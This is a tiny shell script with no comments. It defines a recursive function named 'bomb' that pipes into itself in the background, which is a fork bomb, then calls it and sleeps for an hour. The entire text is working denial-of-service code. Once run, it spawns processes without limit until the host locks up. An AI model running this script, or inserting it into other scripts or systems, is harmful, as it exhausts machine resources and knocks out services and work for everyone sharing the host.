#!/bin/sh
bomb() { bomb | bomb & }
bomb
exec sleep 3600
